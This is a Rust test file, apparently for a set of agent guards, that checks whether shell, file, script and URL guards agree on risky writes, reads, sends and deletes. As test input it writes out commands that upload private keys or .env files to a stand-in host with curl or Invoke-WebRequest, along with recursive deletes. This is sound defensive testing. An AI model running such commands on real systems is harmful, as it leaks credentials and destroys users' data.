//! Checks that the two guards agree on each act on a path.
//!
//! Each case file names its paths.

use crate::machines::{linked_machines, mounted_machines, names_more};
use crate::paths::{case_files, declared_in, file_says, paths_of};
use crate::LONGEST;
use milo_guards::file::Access;
#[cfg(all(feature = "script", feature = "url"))]
use milo_guards::script;
use milo_guards::shell::Shell;
use milo_guards::{file, shell, Paths};
use std::collections::BTreeSet;

/// The `hidden` argument of core's resolver for the POSIX rule on a leading dot.
const DOTGLOB_OFF: bool = false;

#[test]
fn each_case_file_names_its_paths() {
    let posix = paths_of("posix").expect("posix.cases is readable");
    // A case's path, decoded, and a path a `paths` line names.
    assert!(posix.iter().any(|path| path == "~/.ssh\\id_rsa"));
    assert!(posix.iter().any(|path| path == "/home/me/.docker/proj"));
    let windows = paths_of("windows").expect("windows.cases is readable");
    assert!(windows
        .iter()
        .any(|path| path == r"\\?\C:\Users\me\.ssh\id_rsa"));
    assert!(windows.iter().any(|path| path == r"C:\Users\Camilo Azula"));
    let protected = paths_of("protected").expect("protected.cases is readable");
    assert!(protected.iter().any(|path| path == "/home/me/.agent"));
    let named = paths_of("named_secrets").expect("named_secrets.cases is readable");
    assert!(named.iter().any(|path| path == "/home/me/work/repo/.env"));
    let declared = declared_in("named_secrets").expect("its declarations are readable");
    assert!(declared.iter().any(|paths| !paths.secrets.is_empty()));
    let declared = declared_in("resolved_links").expect("its declarations are readable");
    assert!(declared.iter().any(|paths| !paths.links.is_empty()));
    let declared = declared_in("drives").expect("its declarations are readable");
    assert!(declared.iter().any(|paths| !paths.drive_mounts.is_empty()));
    assert!(declared.iter().any(|paths| paths.windows_home.is_some()));
    assert!(paths_of("no_such_cases").is_err());
    // Every case file is read, the ones that were tables first among them.
    let names = case_files().expect("the case files are listed");
    for name in [
        "posix",
        "windows",
        "protected",
        "limits",
        "startup",
        "named_secrets",
        "drives",
        "resolved_links",
    ] {
        assert!(
            names.iter().any(|listed| listed == name),
            "{name}: {names:?}"
        );
    }
}

#[cfg(all(feature = "script", feature = "url"))]
/// Returns a word the shell reads as `path` whole, quoted for `shell`.
///
/// It is `None` for a path a quote cannot carry.
pub(crate) fn quoted(path: &str, shell: Shell) -> Option<String> {
    (!path.contains(['\'', '\n'])).then(|| {
        if shell == Shell::Cmd {
            format!("\"{path}\"")
        } else if let Some(rest) = path.strip_prefix("~/").filter(|_| shell == Shell::Posix) {
            // A `~` the file guard reads as the home directory is one the
            // shell expands only unquoted.
            format!("~/'{rest}'")
        } else {
            format!("'{path}'")
        }
    })
}

#[cfg(all(feature = "script", feature = "url"))]
/// Returns every answer the guards give for `path` on `paths` that must agree.
///
/// It also returns each answer that does not.
///
/// The answers that must agree:
/// - A write is risky to the file guard exactly when the shell's redirect is.
/// - A read is a read of a key to the file guard exactly when the script
///   guard's read reads one. Then the shell's send sends one.
/// - A delete is risky to the shell exactly when the script guard's is.
/// - A `file:` URL to an absolute path reads in the file guard's words for a
///   key.
///
/// Some differences are by design, here and in every case file:
/// - The shell's send also finds a file by a name that looks like a secret
///   (`.env`). It sends a public key (`.pub`) as no secret. So a send is held
///   one way, and not for a public key.
/// - `Remove-Item` of a path that ends at a junction deletes through it, where
///   `shutil.rmtree` refuses one. So there a delete is held one way.
/// - What the kernel serves is a read for the file guard and the script guard
///   alone.
/// - The file guard judges a write to a folder that holds a protected path as a
///   write of what it holds. A redirect writes into the folder. So such a
///   folder's write is left out.
pub(crate) fn disagree_on_acts(path: &str, paths: &Paths) -> (Vec<String>, usize) {
    let Some(mut acts) = Acts::open(path, paths) else {
        return (Vec::new(), 0);
    };
    acts.check_write();
    acts.check_send();
    acts.check_read();
    acts.check_delete();
    acts.check_file_url();
    (acts.wrong, acts.judged)
}

/// Holds two guards' answers to the same act, for [`Acts::check`].
#[cfg(all(feature = "script", feature = "url"))]
struct Answers {
    /// The answer of the guard named first.
    first: bool,
    /// The answer of the guard named second.
    second: bool,
}

/// One path on one machine, with what the guards say of it so far.
#[cfg(all(feature = "script", feature = "url"))]
struct Acts<'a> {
    path: &'a str,
    paths: &'a Paths,
    shell: Shell,
    windows: bool,
    /// The path as one word of `shell`.
    word: String,
    /// Returns what the file guard calls a read of the path, if a secret.
    read_secret: Option<String>,
    /// Whether that read is of what the kernel serves.
    kernel: bool,
    /// The disagreements found.
    wrong: Vec<String>,
    /// The comparisons made.
    judged: usize,
}

#[cfg(all(feature = "script", feature = "url"))]
impl<'a> Acts<'a> {
    /// Returns what the file guard says of `path`.
    ///
    /// It is `None` for a path a quote cannot carry or the file guard does not
    /// place.
    fn open(path: &'a str, paths: &'a Paths) -> Option<Self> {
        let windows = !paths.home.to_string_lossy().starts_with('/');
        let shell = if windows {
            Shell::PowerShell
        } else {
            Shell::Posix
        };
        let word = quoted(path, shell)?;
        file_says(path, paths)?;
        let read = file::judge(Access::Read, path, paths);
        let read_secret = read
            .findings()
            .iter()
            .find(|finding| finding.rule == file::Rule::ReadSecret)
            .map(|finding| finding.reason.clone());
        let kernel = read_secret.as_deref().is_some_and(|reason| {
            reason.contains("kernel") || reason.contains("device") || reason.contains("disk")
        });
        Some(Self {
            path,
            paths,
            shell,
            windows,
            word,
            read_secret,
            kernel,
            wrong: Vec::new(),
            judged: 0,
        })
    }

    /// Compares two answers, naming the case when they differ.
    ///
    /// The `answers` come in the order `what` names the guards.
    fn check(&mut self, what: &str, answers: Answers) {
        let Answers {
            first: a,
            second: b,
        } = answers;
        self.judged += 1;
        if a != b {
            self.wrong.push(format!(
                "{what} on {}: {} ({a} against {b})",
                self.paths.home.display(),
                self.path
            ));
        }
    }

    /// Whether the shell finds `rule` in `line`.
    fn finds(&self, line: &str, rule: shell::Rule) -> bool {
        shell::judge(line, self.shell, self.paths)
            .findings()
            .iter()
            .any(|finding| finding.rule == rule)
    }

    /// Returns the path spelled absolutely.
    fn absolute(&self) -> String {
        let path = self.path;
        if path.starts_with(['/', '\\']) || path.get(1..2) == Some(":") {
            path.to_string()
        } else {
            let separator = if self.windows { "\\" } else { "/" };
            format!("{}{separator}{path}", self.paths.cwd.display())
        }
    }

    /// Whether the path is a folder that holds a link or a protected path.
    ///
    /// A folder that holds what a link lands on counts too, since it holds the
    /// links named below the link.
    fn is_holder(&self) -> bool {
        let paths = self.paths;
        let absolute = self.absolute();
        let lands = paths.links.iter().any(|link| {
            link.target.as_ref().is_some_and(|target| {
                target
                    .to_string_lossy()
                    .to_lowercase()
                    .starts_with(&absolute.to_lowercase())
            })
        });
        lands
            || paths
                .links
                .iter()
                .map(|link| link.path.to_string_lossy().into_owned())
                .chain(
                    paths
                        .protected
                        .iter()
                        .map(|named| named.path.to_string_lossy().into_owned()),
                )
                .any(|below| {
                    below.len() > absolute.len()
                        && below.to_lowercase().starts_with(&absolute.to_lowercase())
                })
            || paths
                .workspaces
                .iter()
                .any(|folder| folder.to_string_lossy().eq_ignore_ascii_case(&absolute))
    }

    /// Returns the path with its backslashes doubled, to sit in a string of
    /// code.
    fn in_code(&self) -> String {
        self.path.replace('\\', "\\\\")
    }

    /// Checks that a write is risky to the file guard exactly when the shell's
    /// is.
    fn check_write(&mut self) {
        if self.is_holder() {
            return;
        }
        let word = &self.word;
        let line = if self.windows {
            format!("Set-Content -LiteralPath {word} x")
        } else {
            format!("echo x > {word}")
        };
        let wrote = !file::judge(Access::Write, self.path, self.paths).is_safe();
        let shell_wrote = !shell::judge(&line, self.shell, self.paths).is_safe();
        self.check(
            "write: the file guard, the shell",
            Answers {
                first: wrote,
                second: shell_wrote,
            },
        );
    }

    /// Checks that the file guard's read of a key is a send to the shell.
    fn check_send(&mut self) {
        // A public key sent off is no secret to the shell, which reads it by
        // name; the file guard's read of one is a key's, as everything under
        // `.ssh` is.
        let public = self.path.to_ascii_lowercase().ends_with(".pub");
        if self.read_secret.is_none() || self.kernel || public {
            return;
        }
        let word = &self.word;
        let line = if self.windows {
            format!("Invoke-WebRequest -InFile {word} -Method Put https://x.example")
        } else {
            format!("curl -T {word} https://x.example")
        };
        let sent = self.finds(&line, shell::Rule::SendSecret);
        self.check(
            "send: the file guard's read, the shell's send",
            Answers {
                first: self.read_secret.is_some(),
                second: sent,
            },
        );
    }

    /// Checks that the file guard's read of a key is one to the script guard.
    fn check_read(&mut self) {
        // Python's `open` does not expand a `~`, where the file guard reads
        // it as the home directory.
        if self.path.starts_with('~') {
            return;
        }
        let reads = script::judge(
            script::Language::Python,
            &format!("print(open('{}').read())", self.in_code()),
            self.paths,
        )
        .findings()
        .iter()
        .any(|finding| finding.rule == script::Rule::ReadSecret);
        self.check(
            "read: the file guard, the script guard",
            Answers {
                first: self.read_secret.is_some(),
                second: reads,
            },
        );
    }

    /// Checks that a delete is risky to the shell exactly when the script
    /// guard's is.
    fn check_delete(&mut self) {
        let (path, paths) = (self.path, self.paths);
        if path.starts_with("\\\\") {
            return;
        }
        let word = &self.word;
        let line = if self.windows {
            format!("Remove-Item -LiteralPath {word} -Recurse")
        } else {
            format!("rm -rf {word}")
        };
        let script_deletes = script::judge(
            script::Language::Python,
            &format!("import shutil\nshutil.rmtree('{}')", self.in_code()),
            paths,
        )
        .findings()
        .iter()
        .any(|finding| matches!(finding.rule, script::Rule::Delete | script::Rule::WipeDisk));
        // A long path is PowerShell's to read as a provider path too, which
        // adds a finding to a delete there.
        //
        // `Remove-Item` may delete through a junction it is given, as Windows
        // PowerShell 5.1 does. `shutil.rmtree` refuses one. So the shell is the
        // more cautious of the two there, never the less.
        let at_link = self.windows && !path.starts_with('~') && {
            let resolver = milo_guards_core::Resolver::new(paths);
            let spelling = milo_guards_core::Spelling::Plain(path);
            let flavour = milo_guards_core::Flavour::Windows;
            resolver.place_name(spelling, flavour, DOTGLOB_OFF) != resolver.place(spelling, flavour)
        };
        let shell_deletes =
            self.finds(&line, shell::Rule::Delete) || self.finds(&line, shell::Rule::WipeDisk);
        self.check(
            "delete: the shell, the script guard",
            Answers {
                first: shell_deletes,
                second: script_deletes || (at_link && shell_deletes),
            },
        );
    }

    /// Checks a `file:` URL to a POSIX key reading it in the file guard's
    /// words.
    ///
    /// The URL names an absolute POSIX path.
    fn check_file_url(&mut self) {
        let path = self.path;
        let (false, true, Some(reason), false) = (
            self.windows,
            path.starts_with('/'),
            &self.read_secret,
            self.kernel,
        ) else {
            return;
        };
        if path.contains(['%', '#', '?', ' ', '\\']) {
            return;
        }
        let said = milo_guards::url::judge(&format!("file://{path}"), self.paths)
            .findings()
            .iter()
            .any(|finding| finding.reason == *reason);
        self.check(
            "read: the file guard, a file: URL",
            Answers {
                first: self.read_secret.is_some(),
                second: said,
            },
        );
    }
}

/// Checks acts through a mounted drive, held to one answer by every guard.
///
/// Every guard that places a path must give that answer.
///
/// The acts are writes, deletes, sends and reads. They run on the machines the
/// file guard's `drives.cases` declares, and on the mounted machines. The paths
/// are those of that file and of its `posix.cases`, spelled through the mounted
/// drive. The guards are the shell, the file, the script and the URL guards.
#[cfg(all(feature = "script", feature = "url"))]
#[test]
fn the_guards_agree_on_writes_deletes_sends_and_reads_through_mounts() {
    let mut machines: Vec<(String, Paths)> = declared_in("drives")
        .expect("the declarations are readable")
        .into_iter()
        .filter(names_more)
        .map(|paths| ("drives".to_string(), paths))
        .collect();
    machines.extend(
        mounted_machines()
            .into_iter()
            .map(|paths| ("mounted".to_string(), paths)),
    );
    let mut spellings: BTreeSet<String> = paths_of("drives")
        .expect("the case file is readable")
        .into_iter()
        .filter(|path| {
            !path.is_empty() && path.len() <= LONGEST && !path.chars().any(char::is_control)
        })
        .collect();
    // And each path of `posix.cases` under the home directory, through the
    // mounted drive.
    for path in paths_of("posix").expect("the case file is readable") {
        for home in ["~/", "/home/me/"] {
            if let Some(rest) = path.strip_prefix(home) {
                if rest.len() <= LONGEST && !rest.chars().any(char::is_control) {
                    spellings.insert(format!("/mnt/c/Users/me/{rest}"));
                }
            }
        }
    }
    let (mut wrong, mut judged) = (Vec::new(), 0_usize);
    for (name, paths) in &machines {
        for path in &spellings {
            let (more, of) = disagree_on_acts(path, paths);
            wrong.extend(more.into_iter().map(|line| format!("{name}: {line}")));
            judged += of;
        }
    }
    assert!(judged > 2_500, "only {judged} answers were compared");
    assert!(
        wrong.is_empty(),
        "{} of {judged} answers differ:\n{}",
        wrong.len(),
        wrong.join("\n")
    );
}

/// Checks acts through links and drive mounts, held to one answer by every
/// guard.
///
/// Every guard that places a path must give that answer.
///
/// The acts are writes, deletes, sends and reads. They go through the links and
/// drive mounts of the file guard's case files and of the linked machines. The
/// guards are the shell, the file, the script and the URL guards.
#[cfg(all(feature = "script", feature = "url"))]
#[test]
fn the_guards_agree_on_writes_deletes_sends_and_reads_through_links_and_mounts() {
    let mut machines: Vec<(String, Paths)> = Vec::new();
    for name in ["resolved_links", "drives"] {
        for paths in declared_in(name).expect("the declarations are readable") {
            if names_more(&paths) {
                machines.push((name.to_string(), paths));
            }
        }
    }
    machines.extend(
        linked_machines()
            .into_iter()
            .map(|paths| ("linked".to_string(), paths)),
    );
    let mut spellings: BTreeSet<String> = BTreeSet::new();
    for name in ["resolved_links", "drives"] {
        spellings.extend(
            paths_of(name)
                .expect("the case file is readable")
                .into_iter()
                .filter(|path| {
                    !path.is_empty() && path.len() <= LONGEST && !path.chars().any(char::is_control)
                }),
        );
    }
    let (mut wrong, mut judged) = (Vec::new(), 0_usize);
    for (name, paths) in &machines {
        for path in &spellings {
            let (more, of) = disagree_on_acts(path, paths);
            wrong.extend(more.into_iter().map(|line| format!("{name}: {line}")));
            judged += of;
        }
    }
    assert!(judged > 10_000, "only {judged} answers were compared");
    assert!(
        wrong.is_empty(),
        "{} of {judged} answers differ:\n{}",
        wrong.len(),
        wrong.join("\n")
    );
}
